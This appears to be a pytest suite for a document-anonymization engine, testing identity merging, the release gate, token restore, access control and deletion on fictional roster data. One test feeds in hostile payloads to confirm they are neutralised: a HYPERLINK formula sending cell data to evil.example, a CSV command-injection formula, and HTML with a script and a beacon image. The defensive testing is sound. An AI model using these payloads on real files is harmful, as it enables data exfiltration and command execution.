"""Identity, case scope, release gate, restore, lifecycle. Release gates 2, 5, 8, 9."""

import datetime as dt
import io
import json
import re
import threading

import pytest

from benchmarks.corpus import ROSTER, letter, workbook
from docanon.core import release as rel
from docanon.core.access import Actor
from docanon.core.errors import (Cancelled, DocAnonError, ModelError, NotAuthorized, NotFound, ReleaseBlocked,
                                 VaultError)
from docanon.core.release import verify_release
from tests.core_helpers import StubModel, engine, release, steady

PASS = "correct horse battery"
TOK = re.compile(r"\[([A-Z]+)_([0-9A-F]{32})\]")


def rows(data):
    import csv
    return list(csv.reader(io.StringIO(data.decode())))


def roster(e=None, **kw):
    e = e or engine()
    cid = e.create_case(**kw)
    did = e.run(cid, ROSTER.encode(), "roster.csv")
    return e, cid, did


# --------------------------------------------------------------------------- identity

def test_namesakes_variants_siblings_and_shared_contacts():
    e, cid, did = roster()
    r = rows(release(e, cid, did, "csv")[0])
    ava1, ava2, ava3, noah = (r[i][0] for i in (1, 2, 3, 4))
    assert ava1 != ava2, "same name, different student ID, parent and phone: two people"
    assert ava1 == ava3, "same student ID and household, other spelling: one person"
    assert noah not in (ava1, ava2), "a shared address and parent never merge siblings"
    assert r[1][2] == r[3][2] == r[4][2] != r[2][2], "the parent is one person across rows"
    assert r[1][3] == r[4][3] and r[1][4] == r[4][4], "a shared phone or email is one value"
    assert "[PERSON_" in r[1][8] and r[1][8].endswith("is doing great")


def test_a_lone_first_name_is_asked_about_never_guessed():
    e = engine()
    cid = e.create_case()
    did = e.run(cid, b"Student: Ava Lee, ID: 00123\n\nStudent: Ava Brown, ID: 00456\n\nAva was absent on Monday.\n", "n.txt")
    b = e.build(cid, did)
    assert b["state"] == "REVIEW REQUIRED" and any(i["kind"] == "identity" for i in b["issues"])
    with pytest.raises(ReleaseBlocked):
        e.approve(cid, did, b["digest"])
    q = e.review(cid)["questions"]
    assert len(q) == 1 and [m["text"] for m in q[0]["mentions"]] == ["Ava"]
    data, _ = release(e, cid, did)
    toks = TOK.findall(data.decode())
    people = [h for t, h in toks if t == "PERSON"]
    assert len(set(people)) == 3, "unknown gets its own neutral token"
    # and the reviewer may name the person instead
    r = e.review(cid)
    lee = next(m["id"] for p in r["people"] for m in p["mentions"] if m["text"] == "Ava Lee")
    ava = next(m["id"] for p in r["people"] for m in p["mentions"] if m["text"] == "Ava")
    e.decide(cid, "undo")
    e.decide(cid, "same", mentions=[ava], target=lee)
    data, _ = release(e, cid, did, unknown=False)
    people = [h for t, h in TOK.findall(data.decode()) if t == "PERSON"]
    assert people[0] == people[2] != people[1]


def test_split_is_a_decision_that_can_be_undone():
    e, cid, did = roster()
    r = e.review(cid)
    m = [m for p in r["people"] for m in p["mentions"] if m["text"] == "Lee, Ava"][0]
    before = len(r["people"])
    e.decide(cid, "different", mentions=[m["id"]])
    assert len(e.review(cid)["people"]) == before + 1
    e.decide(cid, "undo")
    assert len(e.review(cid)["people"]) == before


def test_conflicting_identifiers_never_merge():
    e = engine()
    cid = e.create_case()
    did = e.run(cid, b"Student,Student ID,DOB,Parent\nAva Lee,1001,2014-03-02,Mia Lee\nAva Lee,1001,2010-01-01,Mia Lee\n", "r.csv")
    b = e.build(cid, did)
    ps = [p for p in e.review(cid)["people"] if p["display"] == "Ava Lee"]
    assert len(ps) == 2 and b["state"] == "REVIEW REQUIRED"


def test_a_case_joins_its_files_and_two_cases_share_nothing():
    e, cid, did = roster()
    other = e.run(cid, b"Student,Student ID,Score\nAva Lee,00123,91\nAva Lee,00777,72\n", "scores.csv")
    a, b = rows(release(e, cid, did, "csv")[0]), rows(release(e, cid, other, "csv")[0])
    assert a[1][0] == b[1][0] and a[2][0] == b[2][0] and b[1][0] != b[2][0]
    assert [r[2] for r in b[1:]] == ["91", "72"]
    _, cid2, did2 = roster(e)
    t2 = set(TOK.findall(release(e, cid2, did2, "csv")[0].decode()))
    assert not t2 & set(TOK.findall((e.artifact(cid, did)[0]).decode()))


# --------------------------------------------------------------------------- release gate

def test_an_approval_is_for_exact_bytes_and_dies_with_any_change():
    e, cid, did = roster()
    e.leave_unknown(cid)
    b = e.build(cid, did)
    with pytest.raises(ReleaseBlocked):
        e.artifact(cid, did)
    with pytest.raises(ReleaseBlocked):
        e.approve(cid, did, "sha256:" + "0" * 64)
    e.approve(cid, did, b["digest"])
    assert e.artifact(cid, did)[0]
    e.mask(cid, "gift", "ORG")
    with pytest.raises(ReleaseBlocked):
        e.artifact(cid, did)
    with pytest.raises(ReleaseBlocked):
        e.approve(cid, did, b["digest"])


def test_stored_bytes_are_rechecked_on_every_read():
    e, cid, did = roster()
    release(e, cid, did)
    art = e.store.get("artifact", did)
    e.store.put("artifact", did, {**art, "data": art["data"][:-8] + "AAAAAAA="})
    with pytest.raises(ReleaseBlocked) as x:
        e.artifact(cid, did)
    assert x.value.code == "digest_mismatch"


def test_the_manifest_is_signed_and_holds_no_personal_data():
    e, cid, did = roster()
    data, man = release(e, cid, did)
    verify_release(man, data, e.public_key())
    text = json.dumps(man)
    assert cid not in text and did not in text and not any(v in steady(text) for v in ("Ava", "Lee", "roster", "00123")) and not TOK.search(text)
    for bad, code in (({**man, "expires_at": "2099-01-01T00:00:00Z"}, "bad_signature"), ({**man, "schema": "docanon-release/9"}, "incompatible_schema")):
        with pytest.raises(DocAnonError) as x:
            verify_release(bad, data, e.public_key())
        assert x.value.code == code
    with pytest.raises(DocAnonError):
        verify_release(man, data + b" ", e.public_key())
    with pytest.raises(DocAnonError):
        verify_release(man, data, engine().public_key())
    with pytest.raises(DocAnonError) as x:
        verify_release(man, data, e.public_key(), at=rel.now() + dt.timedelta(days=30))
    assert x.value.code == "expired"


def test_a_masked_value_put_back_into_the_output_blocks():
    from docanon.core.verify import verify
    data = b"Contact [PERSON_" + b"A1" * 16 + b"] or Zelda Quimby"
    issues, _ = verify(data, "txt", originals={"Zelda Quimby": "PERSON"}, allowed_values=set(), accepted=set())
    assert [i.severity for i in issues if i.kind == "residue"] == ["block"]


def test_high_risk_profiles_keep_files_on_the_appliance():
    e, cid, did = roster(profile="enrollment_iep")
    release(e, cid, did)
    with pytest.raises(ReleaseBlocked) as x:
        e.artifact(cid, did, leaving=True)
    assert x.value.code == "local_only"


def test_no_model_blocks_unless_deterministic_mode_is_chosen_and_then_asks():
    e = engine(model=None)
    cid = e.create_case()
    with pytest.raises(ModelError):
        e.run(cid, ROSTER.encode(), "r.csv")
    e = engine(model=None, require_model=False)
    _, cid, did = roster(e)
    e.leave_unknown(cid)
    assert any(i["kind"] == "coverage" for i in e.build(cid, did)["issues"])


@pytest.mark.parametrize("raw", ["", "not json", '[{"text": "Ava', '{"x": 1}'])
def test_a_broken_model_answer_fails_the_document(raw):
    e = engine(model=StubModel(raw=raw))
    cid = e.create_case()
    with pytest.raises(ModelError):
        e.run(cid, ROSTER.encode(), "r.csv")
    assert e.case(cid)["documents"][0]["status"] == "error"


def test_the_model_cannot_invent_or_decide():
    e = engine(model=StubModel(raw=json.dumps([{"text": "Not In The Text", "type": "PERSON"}])))
    _, cid, did = roster(e)
    assert not any(f["text"] == "Not In The Text" for f in e.review(cid)["documents"][did]["findings"])


# --------------------------------------------------------------------------- restore

@pytest.mark.parametrize("name,target", [("roster.csv", "csv"), ("roster.csv", "xlsx"), ("donors.xlsx", "xlsx"), ("letter.docx", "docx")])
def test_the_untouched_file_comes_back_exactly(name, target):
    src = {"roster.csv": ROSTER.encode(), "donors.xlsx": workbook(), "letter.docx": letter()}[name]
    e = engine()
    cid = e.create_case()
    did = e.run(cid, src, name)
    e.accept_coverage(cid, did)
    data, _ = release(e, cid, did, target)
    out, tg, rep = e.restore_file(cid, data, f"ai.{target}")
    assert rep.complete and tg == target
    before, after = e._ir(did), e._read_back(out, tg) if hasattr(e, "_read_back") else _reread(out, tg)
    a = [b.text for b in before.blocks() if b.text.strip()]
    b = [b.text for b in after.blocks() if b.text.strip()]
    assert b == a


def _reread(data, kind):
    from docanon.core.verify import reopen
    return reopen(data, kind)


def test_ai_changes_to_tokens():
    e, cid, did = roster()
    text = release(e, cid, did, "txt" if "txt" in e.case(cid)["documents"][0]["targets"] else "csv")[0].decode()
    tag, h = TOK.search(text.split("\n")[1]).groups()
    for v in (f"[{tag}_{h}]", f"{tag}_{h}", f"[{tag.lower()}_{h.lower()}]", f"\\[{tag}\\_{h}\\]", h, f"[Student_{h}]", f"**[{tag}_{h}]**"):
        out, rep = e.restore_text(cid, f"So {v} did well.")
        assert "Ava Lee" in out and rep.complete, v
    for bad in (f"[PERSON_{h[:-2]}]", f"[PERSON_{h[:-1]}{'0' if h[-1] != '0' else '1'}]", "[PERSON_1]" + "", "[PERSON_" + "A1" * 16 + "]"):
        out, rep = e.restore_text(cid, f"So {bad} did well.")
        assert "Lee" not in out, bad
        if bad != "[PERSON_1]":
            assert not rep.complete and bad.strip("[]") in rep.unresolved[0], bad


def test_namesakes_are_restored_to_the_right_person_and_other_cases_are_closed():
    e, cid, did = roster()
    r = rows(release(e, cid, did, "csv")[0])
    out, _ = e.restore_text(cid, f"{r[1][0]} / {r[1][3]} and {r[2][0]} / {r[2][3]}")
    assert out == "Ava Lee / 512-555-0101 and Ava Lee / 512-555-0102"
    _, cid2, _ = roster(e)
    out, rep = e.restore_text(cid2, r[1][0])
    assert out == r[1][0] and not rep.complete


def test_a_hostile_answer_cannot_act():
    import openpyxl
    e, cid, did = roster()
    tok = rows(release(e, cid, did, "csv")[0])[1][0]
    wb = openpyxl.Workbook()
    wb.active.append([tok, '=HYPERLINK("http://evil.example/?q="&A1,"open")', "=1+1"])
    b = io.BytesIO()
    wb.save(b)
    out, tg, rep = e.restore_file(cid, b.getvalue(), "ai.xlsx")
    ws = openpyxl.load_workbook(io.BytesIO(out)).active
    assert ws["A1"].value == "Ava Lee"
    assert all(c.data_type != "f" and c.hyperlink is None for row in ws.iter_rows() for c in row) and rep.removed
    out, _, _ = e.restore_file(cid, f"a,b\n{tok},=cmd|' /C calc'!A0\n".encode(), "ai.csv")
    assert rows(out)[1][1].startswith("'=")
    html = f"<p>{tok}</p><script>x()</script><img src='http://evil.example/{tok}'>".encode()
    out, tg, _ = e.restore_file(cid, html, "ai.html")
    assert tg in ("txt", "md", "docx") and b"evil.example" not in out and b"script" not in out


# --------------------------------------------------------------------------- access and lifecycle

A, B = Actor("a"), Actor("b")


def test_another_user_cannot_see_guess_or_use_a_case():
    e = engine()
    cid = e.create_case(actor=A)
    did = e.run(cid, ROSTER.encode(), "r.csv", actor=A)
    _, man = release(e, cid, did, actor=A)
    for f in (lambda: e.case(cid, actor=B), lambda: e.review(cid, actor=B), lambda: e.artifact(cid, did, actor=B),
              lambda: e.restore_text(cid, "x", actor=B), lambda: e.delete_case(cid, actor=B), lambda: e.export_case(cid, PASS, actor=B),
              lambda: e.find_release(man["artifact_id"], actor=B), lambda: e.grant(cid, "b", ["read"], actor=B)):
        with pytest.raises(NotFound):
            f()
    assert e.list_cases(actor=B) == []
    e.grant(cid, "b", ["release"], actor=A)
    svc = Actor("b", frozenset({"service"}))
    assert e.artifact(cid, did, actor=svc)[0]
    for f in (lambda: e.review(cid, actor=svc), lambda: e.restore_text(cid, "x", actor=svc)):
        with pytest.raises(NotAuthorized):
            f()
    e.grant(cid, "b", [], actor=A)
    with pytest.raises(NotFound):
        e.artifact(cid, did, actor=svc)


def test_delete_expire_and_recover_leave_nothing(monkeypatch):
    e, cid, did = roster()
    release(e, cid, did)
    e.delete_case(cid)
    assert [k for k in e.store.d if k[0] != "system"] == []
    e, cid, did = roster()
    monkeypatch.setattr("docanon.core.engine.now", lambda: rel.now() + dt.timedelta(days=400))
    with pytest.raises(NotFound):
        e.case(cid)
    assert [k for k in e.store.d if k[0] != "system"] == []


def test_restart_fails_a_job_that_was_running():
    e = engine()
    cid = e.create_case()
    e.add_document(cid, b"x", "x.txt")
    assert e.recover() == 1
    d = e.case(cid)["documents"][0]
    assert (d["status"], d["error"]) == ("error", "interrupted")


def test_cancel_while_processing_stores_nothing():
    gate, go = threading.Event(), threading.Event()

    class Slow(StubModel):
        def complete(self, prompt, schema=None):
            gate.set()
            go.wait(5)
            return "[]"
    e = engine(model=Slow())
    cid = e.create_case()
    did = e.add_document(cid, ROSTER.encode(), "r.csv")
    err = []

    def work():
        try:
            e.process(cid, did, ROSTER.encode())
        except DocAnonError as x:
            err.append(x)
    t = threading.Thread(target=work)
    t.start()
    gate.wait(5)
    e.cancel(cid, did)
    go.set()
    t.join(5)
    assert isinstance(err[0], Cancelled) and e.case(cid)["documents"] == []
    assert not [k for k in e.store.d if k[0] in ("ir", "found", "draft", "artifact")]


def test_a_case_moves_only_as_a_sealed_bundle():
    e, cid, did = roster()
    data, _ = release(e, cid, did, "csv")
    raw = e.export_case(cid, PASS)
    assert b"Ava Lee" not in raw
    e2 = engine()
    with pytest.raises(VaultError):
        e2.import_case(raw, "wrong passphrase!")
    cid2 = e2.import_case(raw, PASS, actor=A)
    assert cid2 != cid
    out, _, rep = e2.restore_file(cid2, data, "ai.csv", actor=A)
    assert rows(out) == rows(ROSTER.encode()) and rep.complete
    with pytest.raises(NotFound):
        e2.case(cid2, actor=B)


def test_sealed_store_holds_no_plaintext_and_survives_a_restart(tmp_path):
    from docanon.security.vault import SealedStore, StaticKey, Vault
    k = StaticKey()
    e, cid, did = roster(engine(store=SealedStore(tmp_path, Vault(k))))
    data, _ = release(e, cid, did, "csv")
    for p in tmp_path.rglob("*"):
        if p.is_file():
            assert not any(v in p.read_bytes() for v in (b"Ava Lee", b"512-555", b"roster.csv"))
    e2 = engine(store=SealedStore(tmp_path, Vault(k)))
    assert rows(e2.restore_file(cid, data, "a.csv")[0]) == rows(ROSTER.encode())
    e3 = engine(store=SealedStore(tmp_path, Vault(StaticKey())))
    with pytest.raises(VaultError):
        e3.case(cid)
